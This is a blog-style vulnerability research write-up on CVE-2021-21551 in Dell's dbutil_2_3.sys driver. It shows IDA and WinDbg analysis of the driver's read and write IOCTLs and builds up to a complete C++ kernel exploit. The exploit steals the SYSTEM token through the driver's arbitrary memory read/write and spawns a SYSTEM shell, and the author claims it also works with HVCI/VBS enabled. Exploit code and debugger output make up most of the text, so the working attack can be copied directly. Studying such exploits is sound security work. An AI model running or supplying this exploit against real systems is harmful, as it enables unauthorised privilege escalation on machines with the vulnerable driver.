# CVE-2021-21551 : Dell's 11 year old driver

Before we start :
- In this blog specifically, I will be just trying to do the "data-only" attack, to steal the system token. I will not be creating ROPs or the PTE method, though, I will indeed do them in the next blog and talk a little about them. 
- Hard coded offsets, please make sure you find the offset of your own machine. I will try to provide help with that
- People before me wrote this, I apologize if I don't mention them here

## 0x00. Background

dbutil_2_3.sys is a dell driver that existed from 2009. It contains a servre vulnerability, since it takes user input as parameters for a memmove call later in the driver. The vulnerability was waiting to be exploited for 11 years (that's if it wasn't exploited in the wild).

I used connor's blog [here](https://connormcgarr.github.io/cve-2020-21551-sploit/), He also did it for crowdstrike [here](https://www.crowdstrike.com/en-us/blog/cve-2021-21551-learning-through-exploitation/).
So I would obviously recommend reading his blogs too, since he covered alot of stuff compared to this one. I will be covering PTE bit flipping later and explain more about why it used to work. Also covering HCVI, and more stuff to come.

For now, as I mentioned above, the driver just takes user input and takes them as parameters into the the call to memmove, leading to a BSOD if you didn't manage correctly. The main obstacles that you _might_ face are kCFG and SMEP in this blog.

Let's start.

## 0x01. Driver Analysis

I will be providing the driver in the repo just incase you would like to follow me to understand more (it's always good to do hands on). Feel free to do whatever you want.

opening the driver in IDA, we are welcomed to our beloved interface.

<img width="1668" height="824" alt="image" src="https://github.com/user-attachments/assets/23000f1e-060e-404d-9a80-018e168e6c38" />

Scrolling down in the "DriverEntry" function, we will see that it calls another function below :

<img width="1514" height="637" alt="image" src="https://github.com/user-attachments/assets/d735ada9-dd0d-4c28-a45a-f6eb2d118e60" />

Double clicking on it, we see the following function :

<img width="1061" height="733" alt="image" src="https://github.com/user-attachments/assets/b7b37d98-57d4-4413-a496-fcef00f8db8b" />

I will be calling this function as "FxDriverEntry", and it's the function that runs right after the driver is called/used. "DriverEntry" is developer supplied, it loads before FxDriverEntry as we can see in this driver.

Looking at the function we are in now, we can find the driver name, which we can use to create a handle to the driver. And this is the first step when it comes to reverse engineering a driver for exploitation or vulnerability research.

Here it is incase it's not clear :

<img width="644" height="208" alt="image" src="https://github.com/user-attachments/assets/378b8a0b-7665-458e-a53f-7744134eb5ee" />

For our next step, we need to find the IOCTL (Input/output control) function, which is the function responsible for managing input and output requests which we can use to send our buffer. Since the driver is not even that long, we could easily find it. Which makes life much easier for us. 

After some looking around, we see that the function called "sub_11170", is the function responsible for the IOCTL codes. Let's rename it to DispatchIo for better understanding later.

Looking at the function, we see alot of branches which indicates that it is probably alot of if/switch statements indicating that it is the IOCTL function, looking deeper, we see that the "codes" are 4 bytes, which confirms that this is the IOCTL function :

<img width="1047" height="506" alt="image" src="https://github.com/user-attachments/assets/b2324a90-fa70-42dc-832f-366ed787dd19" />

Looking more into the IOCTLs (they are 17ish IOCTL codes, I won't go through everyone).

The first IOCTL that caught my attention is IOCTL code : 0x9B0C1EC8

<img width="1083" height="636" alt="image" src="https://github.com/user-attachments/assets/a9b4d7da-4975-4407-ae79-10fd04a14856" />

Let's now go through the conditions to see how it takes the input from the IOCTL.

The jump under our IOCTL takes us to the next instruction (since our IOCTL will equal the value in eax, the return value will be zero, hence the driver will take the jump) : 

<img width="628" height="630" alt="image" src="https://github.com/user-attachments/assets/b72504a5-34ab-4086-b549-8c18d263a969" />

We will see later what "edx" is, but as we know from our logic gates, XOR zeros if inputs are the same, so (1 XOR 1) or (0 XOR 0) returns 0, so this zeros our edx.

it jumps directly to the next block without any conditions and it takes us to a the interesting block. It moves the value inside "rdi" into "rcx" which we will see what they are later. Then, the next instruction is a call instruction to another function :

<img width="645" height="300" alt="image" src="https://github.com/user-attachments/assets/88418535-6cb6-4e5c-b8c9-123b0197df71" />

Double clicking on the function being called, we see that later on, it calls memmove, this may indicate that we control what goes into the memmove method :

<img width="1212" height="686" alt="image" src="https://github.com/user-attachments/assets/ea744e30-9fc0-4134-83f2-a8f14d99167a" />

Now that we have identified the vulnerability, which is a probably just a write primitve, we need to think about how the memmove takes input.

Looking at any resource explaining memmove, we see that it takes 3 parameters (you can take a look at this [here](https://en.cppreference.com/c/string/byte/memmove)) :

<img width="1154" height="296" alt="image" src="https://github.com/user-attachments/assets/478a53a7-5434-4f77-b2d4-750dbe428878" />

```cpp
void* memmove( void* dest, const void* src, size_t count );
```

- The first parameter is the destination address, in other words, where do we want our buffer (if we control it) exist in memory
- The second parameter is the source, where it comes from. Let's say you have a token in a variable called "adminToken", we will take the address of this function and put it in the destination parameter (which is also an address).
- The size is just the number of bytes to copy.

Now, back to our driver, if we really struggle to read the assembly code (which you should learn to be really efficent with), you could press "TAB" and then wait for the decompilation to take place as shown below :

<img width="1140" height="739" alt="image" src="https://github.com/user-attachments/assets/2592fce8-d927-4c93-afe9-32e52d1ce262" />

If we happen to control parameters of memmove (being rdx, rcx or eax), we can from there pivot to privilege escalation.

## 0x02. Hunting for Write

We need to figure out what we control in these parameters, and we can do that from windbg (because I am lazy).

From here, let's just send random buffer to the driver and see what parameters we control.

I will be using 2 main windows API functions, [DeviceIoControl](https://learn.microsoft.com/en-us/windows/win32/api/ioapiset/nf-ioapiset-deviceiocontrol) and [CreateFileA](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilea).

Here how it will look like :

```cpp
#include <windows.h>
#include <psapi.h>
#include <ioapiset.h>
#include <stdio.h>
#include <fileapi.h>

#define IOCTL_CODE 0x9B0C1EC8

int main(){
    HANDLE hDevice = CreateFileA(
        "\\\\.\\DBUtil_2_3", 
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        0x3,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    DWORD buf = 0xdeadbeefdaedcafe;
 
    DWORD byte = 0;
    BOOL hResult = DeviceIoControl(
        hDevice,
        IOCTL_CODE,
        &buf,
        0x18,
        &buf,
        0x18,
        &byte,
        NULL
    );
}
```

Now, for the "0x18", this is the required size of our input or else the driver will return a status code, as shown here (this is found at the function that calls memmove later) : 

<img width="703" height="504" alt="image" src="https://github.com/user-attachments/assets/a5d7a500-758b-4440-b228-c276c9f7b71d" />

Where ecx is 0x18 in that case.
If we don't statisfy that condition, we are met with status code 0x0C000000D which is a "STATUS_INVALID_PARAMETER" error :

<img width="382" height="172" alt="image" src="https://github.com/user-attachments/assets/1bf7611d-0872-4327-a386-4d3f4f72dbc7" />

So we need to pass the correct size, which meets the condition and continues to the correct block :

<img width="695" height="213" alt="image" src="https://github.com/user-attachments/assets/23af24b3-2e8d-4f92-b099-dc53e03c86a7" />

Back to our poc, we also see that I am passing 0xdeadbeefdaedcafe, which is 8 bytes. This is eventually moved as an address into rcx before the size comparsion (in the IOCTL function before the call):

<img width="469" height="238" alt="image" src="https://github.com/user-attachments/assets/4eb1d9d9-cd4f-48b7-bbe1-2e8462aad700" />

And here is our input in rcx :

<img width="1362" height="670" alt="image" src="https://github.com/user-attachments/assets/bde47c2c-4c3a-42c6-8813-56a5da943944" />

Let's use `unsigned long long` for our variables so that we can input 8 byte of data :

```cpp
    unsigned long long buf = 0xdeadbeefdaedcafe;
    DWORD byte = 0;
```

Then we send it to the driver just to confirm that we send 8 bytes :

```cpp
bp dbutil_2_3+13A2
```

And as we can see, we are passing 8 bytes :

```
Breakpoint 0 hit
dbutil_2_3+0x13a2:
fffff804`4b0513a2 488bcf          mov     rcx,rdi
kd> r rdi
rdi=ffffdf8bbe2e7ec0
kd> dqs rdi
Target is not responding.  Attempting to reconnect...
ffffdf8b`be2e7ec0  ffffdf8b`c30cefc0
ffffdf8b`be2e7ec8  00000000`00000018
ffffdf8b`be2e7ed0  00000000`00000000
ffffdf8b`be2e7ed8  00000000`05000213
ffffdf8b`be2e7ee0  00000000`00000000
ffffdf8b`be2e7ee8  00000000`00000000
ffffdf8b`be2e7ef0  fffff804`4b051590 dbutil_2_3+0x1590
ffffdf8b`be2e7ef8  ffffdf8b`be2e7ec0
ffffdf8b`be2e7f00  00000000`00000000
ffffdf8b`be2e7f08  00000000`00000000
ffffdf8b`be2e7f10  00000000`00000000
ffffdf8b`be2e7f18  00000000`00000000
ffffdf8b`be2e7f20  00000000`00000000
ffffdf8b`be2e7f28  00000000`00000000
ffffdf8b`be2e7f30  00000000`00000000
ffffdf8b`be2e7f38  00000000`00000000
kd> dqs poi(rdi)
ffffdf8b`c30cefc0  deadbeef`daedcafe   <------------------ HERE
ffffdf8b`c30cefc8  00000000`000000a0
ffffdf8b`c30cefd0  00007ff6`b10ff2f8
```

Looking at 'rcx' after the memmove call, we see that our input gets passed in rcx :

```cpp
kd> p
Target is not responding.  Attempting to reconnect...
dbutil_2_3+0x5309:
fffff804`4b055309 488d542420      lea     rdx,[rsp+20h]
kd> dqs poi(rcx)
deadbeef`daedcafe  ????????`????????
deadbeef`daedcb06  ????????`????????
deadbeef`daedcb0e  ????????`????????
deadbeef`daedcb16  ????????`????????
deadbeef`daedcb1e  ????????`????????
deadbeef`daedcb26  ????????`????????
deadbeef`daedcb2e  ????????`????????
deadbeef`daedcb36  ????????`????????
deadbeef`daedcb3e  ????????`????????
deadbeef`daedcb46  ????????`????????
deadbeef`daedcb4e  ????????`????????
deadbeef`daedcb56  ????????`????????
deadbeef`daedcb5e  ????????`????????
deadbeef`daedcb66  ????????`????????
deadbeef`daedcb6e  ????????`????????
deadbeef`daedcb76  ????????`????????
kd> r rcx
rcx=ffffdf8bbe720900
kd> dqs rcx
ffffdf8b`be720900  deadbeef`daedcafe
ffffdf8b`be720908  00000000`000000a0
```

But of we pass our stuff here, we will not be able to utilize the memmove vulnerability. We need to understand what the instruction are trying to do exactly.

Since we know the size of the input is 0x18 bytes, we use it to pass variables as our input and see what exactly gets used, etc. 

So I will be creating an array called buf, that will have 3 elements for now, being 0x41s, 0x42s and 0x43 (just so we can identify what exactly was being used).

and it will look like this :

```cpp
    unsigned long long buf[3] {0};
    buf[0] = 0x4141414141414141;
    buf[1] = 0x4242424242424242;
    buf[2] = 0x4343434343434343;
```

Running this with the same breakpoint, we see that rdi has the 0x18 worth of data, being our 0x41s, 0x42s and 0x43s :
<img width="1582" height="789" alt="image" src="https://github.com/user-attachments/assets/06dbe118-4772-4312-be31-d6d629a9d155" />

Pressing 'g' nothing happens, no BSOD.

But if we add the 4th element, we will see that we get a "SYSTEM SERVICE EXCEPTION" BSOD, this is because to some point, we are moving an invalid address, being one of the buf[] elements.
After stepping through instructions and understanding what's going on, we will need to come back to IDA for a minute.

If we look at the function that contains the call to memmove, we will see that there are comments on the right of some instructions, these are the parameters that will be passed into memmove, setting a breakpoint before would only make sense to see what exacly gets passed at the end :

<img width="839" height="549" alt="image" src="https://github.com/user-attachments/assets/d62643e1-62bf-4ab3-883c-7dd29d3b6d19" />

We need to keep an eye at rcx, r8 and rdx in windbg.

First, we set a breakpoint at dbutil_2_3+52E1 :

```cpp
bp dbutil_2_3+52E1
```

then we run our program and observe :

<img width="1403" height="744" alt="image" src="https://github.com/user-attachments/assets/aff93f9e-aa78-4297-a1a0-cab578c967df" />

Looking at this, we can quickly tell that we control dst and src but not the size. Let's visualize this :

```cpp
    buf[0] = 0x4141414141414141;    nothing about this field
    buf[1] = 0x4242424242424242;   <----- rcx (the destination from IDA) (but only half of it was copied)
    buf[2] = 0x4343434343434343;   Nothing about this field
    buf[3] = 0x4545454545454545;   <--- (is what gets written, our value) This was RDX
```

Now that we have identitfied what exactly we control, we can now proceed to confirm the write primitive and ensure a safe exit after execute our binary.

There are alot of ways to do that, the way I am gonna confirm that is by using `KUSER_SHARED_DATA` at an offset of 0x800 which is 0xFFFFF78000000800 as my way to do it. (I got this method from connor's blog)

So, we will basically put this `0xFFFFF78000000800` in our buf[1], and the value we want to write to in at buf[3]. Sounds really simple.

Here is how it will look now :

```cpp
    buf[0] = 0x4141414141414141;
    buf[1] = 0xFFFFF78000000800;
    buf[2] = 0x0000000000000000;
    buf[3] = 0x4545454545454545;
```

And here is our win :

```cpp
kd> p
dbutil_2_3+0x5301:
fffff806`20545301 e88ac4ffff      call    dbutil_2_3+0x1790 (fffff806`20541790)
kd> r rdx
rdx=ffffcb08f70e99d8
kd> r rcx
rcx=fffff78000000800
kd> dqs rcx
Target is not responding.  Attempting to reconnect...
fffff780`00000800  00000000`00000000
fffff780`00000808  00000000`00000000
fffff780`00000810  00000000`00000000
fffff780`00000818  00000000`00000000
fffff780`00000820  00000000`00000000
fffff780`00000828  00000000`00000000
fffff780`00000830  00000000`00000000
fffff780`00000838  00000000`00000000
fffff780`00000840  00000000`00000000
fffff780`00000848  00000000`00000000
fffff780`00000850  00000000`00000000
fffff780`00000858  00000000`00000000
fffff780`00000860  00000000`00000000
fffff780`00000868  00000000`00000000
fffff780`00000870  00000000`00000000
fffff780`00000878  00000000`00000000
kd> p
Target is not responding.  Attempting to reconnect...
dbutil_2_3+0x5306:
fffff806`20545306 488b0b          mov     rcx,qword ptr [rbx]
kd> dqs rcx
fffff780`00000800  45454545`45454545
fffff780`00000808  00000000`00000000
```

We now have what we can call a "Write Primitive".

Let's hunt for it's twin.

## 0x03. Looking for the second arm.

Since we now have the write primitive, we will now need to look for a read primitve, and since we have alot of IOCTL codes, there is a high chance we find an IOCTL that happens to read addresses.

Looking at IOCTLs, we see one right above the write IOCTL being '0x9B0C1EC4'.

Let's walkthrough it to understand more. Looking at the case where the IOCTL comparsion succeeds, we see that a value of "1" is moved into dl :

<img width="600" height="352" alt="image" src="https://github.com/user-attachments/assets/12b96e87-37a0-47d5-af6f-80717590cf33" />
<img width="314" height="183" alt="image" src="https://github.com/user-attachments/assets/6c58a5ad-cef7-400d-8f02-5bc69ff0cc1c" />

Then it takes us to the **same** call to the block that calls memmove later :

<img width="277" height="184" alt="image" src="https://github.com/user-attachments/assets/c7ea2868-9afb-4b43-a867-07e99153d0d1" />

If we look closely to the function, we will see there is a test with 'dl' and itself, meaning that this is a register that if zero, jumps to the block on the right, if 1 (1 in our case), it will jump to new block (which is on the left in the image below), which is a block we have never ran into before :

<img width="801" height="483" alt="image" src="https://github.com/user-attachments/assets/cacbc7af-737a-4877-a14c-65e95cdc0106" />

Here is our script so far :

```cpp
#include <windows.h>
#include <psapi.h>
#include <ioapiset.h>
#include <stdio.h>
#include <fileapi.h>

#define IOCTL_CODE 0x9B0C1EC8
#define IOCTL_CODE_r 0x9B0C1EC4
int main(){
    HANDLE hDevice = CreateFileA(
        "\\\\.\\DBUtil_2_3", 
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        0x3,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    unsigned long long buf[4] {0};
    
    memset(buf, 0x00, 0x20);
    
    //buf[0] = 0x4141414141414141;
    buf[0] = 0x0000000000000000;
    buf[1] = 0xFFFFF78000000800;
    //buf[3] = 0x4545454545454545;
    buf[2] = 0x0000000000000000;
    buf[3] = 0xDEADBEEF56789012;
    DWORD byte = 0;
    BOOL hResult = DeviceIoControl(
        hDevice,
        IOCTL_CODE,
        buf,
        sizeof(buf),
        buf,
        sizeof(buf),
        &byte,
        NULL
    );
    
    buf[3] = 0x0000000000000000;
    BOOL hResult1 = DeviceIoControl(
        hDevice,
        IOCTL_CODE_r,
        buf,
        sizeof(buf),
        buf,
        sizeof(buf),
        &byte,
        NULL
    );
    
    for(int i = 0; i < 4; i++){
        printf("[+] readable addresses at %d : 0x%p\n", i, buf[i]);
    }

}
```

I just added a new DeviceIoControl call that uses the second IOCTL to send our buffer. If we are correct, rcx will contain the old value from the write primitive, being "0xDEADBEEF56789012", and the reason why I am zeroing buf[3] is just to make space for the address that will be overwritten (it will be overwritten anyway whatever you have in it) and as a way for us to differentiate.

All that being said, we can also see that the source parameter is also not included in this block.

Lets now run windbg at dbutil_2_3+0x52f4:

```
bp dbutil_2_3+0x52f4
```

Then run our poc to inspect the value rdx and rcx before the memmove call :

```
kd> p
dbutil_2_3+0x52f2:
fffff802`7a8d52f2 7409            je      dbutil_2_3+0x52fd (fffff802`7a8d52fd)
kd> p
dbutil_2_3+0x52f4:
fffff802`7a8d52f4 488bd1          mov     rdx,rcx
kd> r rcx
rcx=fffff78000000800
kd> r rdx
rdx=000000009b0c1f01
kd> dqs rdx L2
Target is not responding.  Attempting to reconnect...
00000000`9b0c1f01  ????????`????????
00000000`9b0c1f09  ????????`????????
kd> dqs rcx L2
Target is not responding.  Attempting to reconnect...
fffff780`00000800  deadbeef`56789012
fffff780`00000808  00000000`00000000
kd> p
dbutil_2_3+0x52f7:
fffff802`7a8d52f7 498d4918        lea     rcx,[r9+18h]
kd> r rdx
rdx=fffff78000000800
kd> dqs rdx
fffff780`00000800  deadbeef`56789012
fffff780`00000808  00000000`00000000
```

We see rcx holding our address in buf[1], and from there, moved into rdx, where rcx is later zeroed out from the move of "r8+18" :

```
kd> dqs r9+18h L3
ffff8009`3926d998  00000000`00000000
ffff8009`3926d9a0  00000000`00000000
ffff8009`3926d9a8  00000000`40040040
```

we we only enter memmove with rdx (being the source) and r8 being the size, with our destination "rcx" zeroed out.

after pressing "g" in windbg and looking at our program, we will see that it successfully read buf[3] even after it was zeroed out before the second IOCTL code instruction :

<img width="526" height="159" alt="image" src="https://github.com/user-attachments/assets/0721a567-c204-4e77-8c11-02e66462e3fb" />

Hence, confirming our R/W primitives. From here, we can preform a Data-only attack (Which is basically for our case useful for token stealing without altering program execution flow).

Let's start with the escalation.

## 0x04. Escalation

First, let's make our R/W IOCTL request functions because we will be reading alot of addresses :

```cpp
ULONG64 KernelRead(ULONG64 src)
{
    ULONG64 buf[4] = { 0 };
    buf[1] = src;
    DWORD bytes = 0;

    DeviceIoControl(hDriver, IOCTL_READ,
        buf, sizeof(buf),
        buf, sizeof(buf),
        &bytes, NULL);

    return buf[3];
}

VOID KernelWrite(ULONG64 dst, ULONG64 value)
{
    ULONG64 buf[4] = { 0 };
    buf[1] = dst;
    buf[3] = value;
    DWORD bytes = 0;

    DeviceIoControl(hDriver, IOCTL_WRITE,
        buf, sizeof(buf),
        buf, sizeof(buf),
        &bytes, NULL);
}
```

Then, we will need the ntoskernel.exe (since it's the base of the kernel) via EnumDeviceDriver. You can make it dynamic, but it's usually just the first object in the driver array (so in our case, drivers[0] if you want to use it) :

```cpp
ULONG64 GetKernelBase(const char* name)
{
    LPVOID drivers[1024];
    DWORD needed;
    char drvName[256];

    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);

    int count = needed / sizeof(LPVOID);
    for (int i = 0; i < count; i++)
    {
        GetDeviceDriverBaseNameA(drivers[i], drvName, sizeof(drvName));
        if (!strcmp(drvName, name))
            return (ULONG64)drivers[i];
    }
    return 0;
}
```

Then, we will need to get offset between ntoskrnl.exe and "PsInitialSystemProcess", so in windbg, you can run the following :

```
kd> ? PsInitialSystemProcess - nt 
Evaluate expression: 13616160 = 00000000`00cfc420
```

and then set it as a variable (or hardcode it, feel free) :

```cpp
#define PS_INITIAL_SYSTEM_PROC 0xcfc420
. . .
    ULONG64 ntBase = GetKernelBase("ntoskrnl.exe");
    if (!ntBase) {
        printf("[-] Failed to get ntoskrnl.exe base\n");
        return;
    }
    printf("[+] ntoskrnl.exe base: 0x%llx\n", ntBase);

    ULONG64 psInitAddr = ntBase + PS_INITIAL_SYSTEM_PROC;
    printf("[+] PsInitialSystemProcess address: 0x%llx\n", psInitAddr);
    ULONG64 systemEprocess = KernelRead(psInitAddr);
```

We can now check our offsets for token stealing by running this command in windbg :

```
kd> dt nt!_EPROCESS
   +0x000 Pcb              : _KPROCESS
   +0x438 ProcessLock      : _EX_PUSH_LOCK
   +0x440 UniqueProcessId  : Ptr64 Void
   +0x448 ActiveProcessLinks : _LIST_ENTRY
. . .
   +0x4b8 Token            : _EX_FAST_REF
```

or you can just type "Token" after it and it will give you the token's offset from the EPROCESS :

```
kd> dt nt!_EPROCESS Token
   +0x4b8 Token : _EX_FAST_REF
```
Now that you have the System Eprocess address, you can print the token if you want :

```cpp
#define TOKEN_OFFSET 0x4b8
. . . 
    printf("[+] SYSTEM EPROCESS: 0x%llx\n", systemEprocess);
    ULONG64 systemToken = KernelRead(systemEprocess + TOKEN_OFFSET);
    printf("[+] SYSTEM token: 0x%llx\n", systemToken);
```

We can now start with the process list walking to look for our process address (which we will use to overwrite our own token with the system token) : 

```cpp
// I keep adding macros at the top, please note them

#define TOKEN_OFFSET            0x4b8
#define PROCESSLINKS_OFFSET     0x448
#define PID_OFFSET              0x440
 . . . 
    DWORD ourPid = GetCurrentProcessId();
    ULONG64 currentEprocess = systemEprocess;
    BOOL found = FALSE;

    while (TRUE)
    {
        ULONG64 flink = KernelRead(currentEprocess + PROCESSLINKS_OFFSET);
        currentEprocess = flink - PROCESSLINKS_OFFSET;

        ULONG64 pid = KernelRead(currentEprocess + PID_OFFSET);

        if ((DWORD)pid == ourPid)
        {
            printf("[+] Found our EPROCESS: 0x%llx\n", currentEprocess);
            found = TRUE;
            break;
        }

        if (currentEprocess == systemEprocess) {
            printf("[-] Could not find our EPROCESS in list\n");
            return;
        }
    }

    if (!found) return;
```

We first get our own PID (Process ID number), and then we basically loop through all of the processes, if the PID, matches the PID in the value at offset "0x440" (Which is the UniqueProcessID field holding the PID), we have found our Eprocess and then we proceed to write the systemEprocess+Token offset with our Eprocess+Token, then we achieve Full Privilege escalation. 

And then we run a new cmd shell that will spawn an NT/AUTHORITY shell :

```cpp
    printf("[+] Overwriting our token with SYSTEM token...\n");
    KernelWrite(currentEprocess + TOKEN_OFFSET, systemToken); // Or SystemEprocess_varname+token will also work.

    printf("[+] Token successfully overwritten!\n");
    printf("[+] Spawning SYSTEM shell...\n\n");
    system("cmd.exe");
```

You can some error handling if you want, but the goal was to explain the concept.

Let's take a look at our final version of the code :

```cpp
#include <Windows.h>
#include <Psapi.h>
#include <stdio.h>

#define IOCTL_READ  0x9B0C1EC4
#define IOCTL_WRITE 0x9B0C1EC8

#define TOKEN_OFFSET            0x4b8
#define PROCESSLINKS_OFFSET     0x448
#define PID_OFFSET              0x440
#define PS_INITIAL_SYSTEM_PROC  0xcfc420

HANDLE hDriver;

ULONG64 KernelRead(ULONG64 src)
{
    ULONG64 buf[4] = { 0 };
    buf[1] = src;
    DWORD bytes = 0;

    DeviceIoControl(hDriver, IOCTL_READ,
        buf, sizeof(buf),
        buf, sizeof(buf),
        &bytes, NULL);

    return buf[3];
}

VOID KernelWrite(ULONG64 dst, ULONG64 value)
{
    ULONG64 buf[4] = { 0 };
    buf[1] = dst;
    buf[3] = value;
    DWORD bytes = 0;

    DeviceIoControl(hDriver, IOCTL_WRITE,
        buf, sizeof(buf),
        buf, sizeof(buf),
        &bytes, NULL);
}

ULONG64 GetKernelBase(const char* name)
{
    LPVOID drivers[1024];
    DWORD needed;
    char drvName[256];

    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);

    int count = needed / sizeof(LPVOID);
    for (int i = 0; i < count; i++)
    {
        GetDeviceDriverBaseNameA(drivers[i], drvName, sizeof(drvName));
        if (!strcmp(drvName, name))
            return (ULONG64)drivers[i];
    }
    return 0;
}

void main(void)
{

    hDriver = CreateFileA("\\\\.\\DBUtil_2_3",
        GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, 0, NULL);

    if (hDriver == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: 0x%lx\n", GetLastError());
        printf("    Is dbutil_2_3.sys loaded?\n");
        return;
    }
    printf("[+] Driver handle obtained: 0x%p\n", hDriver);

    ULONG64 ntBase = GetKernelBase("ntoskrnl.exe");
    if (!ntBase) {
        printf("[-] Failed to get ntoskrnl.exe base\n");
        return;
    }
    printf("[+] ntoskrnl.exe base: 0x%llx\n", ntBase);

    ULONG64 psInitAddr = ntBase + PS_INITIAL_SYSTEM_PROC;
    printf("[+] PsInitialSystemProcess address: 0x%llx\n", psInitAddr);

    ULONG64 systemEprocess = KernelRead(psInitAddr);
    if (!systemEprocess) {
        printf("[-] Failed to read SYSTEM EPROCESS\n");
        printf("    Check PS_INITIAL_SYSTEM_PROC offset for your build\n");
        return;
    }
    printf("[+] SYSTEM EPROCESS: 0x%llx\n", systemEprocess);

    ULONG64 systemToken = KernelRead(systemEprocess + TOKEN_OFFSET);
    printf("[+] SYSTEM token: 0x%llx\n", systemToken);

    printf("[+] Walking EPROCESS list for PID: %d\n", GetCurrentProcessId());

    DWORD ourPid = GetCurrentProcessId();
    ULONG64 currentEprocess = systemEprocess;
    BOOL found = FALSE;

    while (TRUE)
    {
        ULONG64 flink = KernelRead(currentEprocess + PROCESSLINKS_OFFSET);
        currentEprocess = flink - PROCESSLINKS_OFFSET;

        ULONG64 pid = KernelRead(currentEprocess + PID_OFFSET);

        if ((DWORD)pid == ourPid)
        {
            printf("[+] Found our EPROCESS: 0x%llx\n", currentEprocess);
            found = TRUE;
            break;
        }
        if (currentEprocess == systemEprocess) {
            printf("[-] Could not find our EPROCESS in list\n");
            return;
        }
    }

    if (!found) return;

    printf("[+] Overwriting our token with SYSTEM token...\n");
    KernelWrite(currentEprocess + TOKEN_OFFSET, systemToken);

    ULONG64 newToken = KernelRead(currentEprocess + TOKEN_OFFSET);
    printf("[+] Token successfully overwritten!\n");
    printf("[+] Spawning SYSTEM shell...\n\n");
    system("cmd.exe");

}
```


Compiling this and running it in our vicitim, indeed spawns a SYSTEM shell as expected :

<img width="621" height="389" alt="image" src="https://github.com/user-attachments/assets/3eae6bbd-bacc-41dd-8cbf-ca71031df61e" />

We love to see it.


## 0x0?. Data-only attacks bypass HVCI and VBS

I made an attempt to run the driver and the exploit in a machine where HVCI and VBS were enabled, I was not expecting it to work :

<img width="807" height="686" alt="image" src="https://github.com/user-attachments/assets/8bc385d3-b26d-4b92-ae7b-4d9ffc731a46" />

Thank you for reading, please let me know if you have any questions or corrections. It's always welcomed and appreicated.

Until next time!

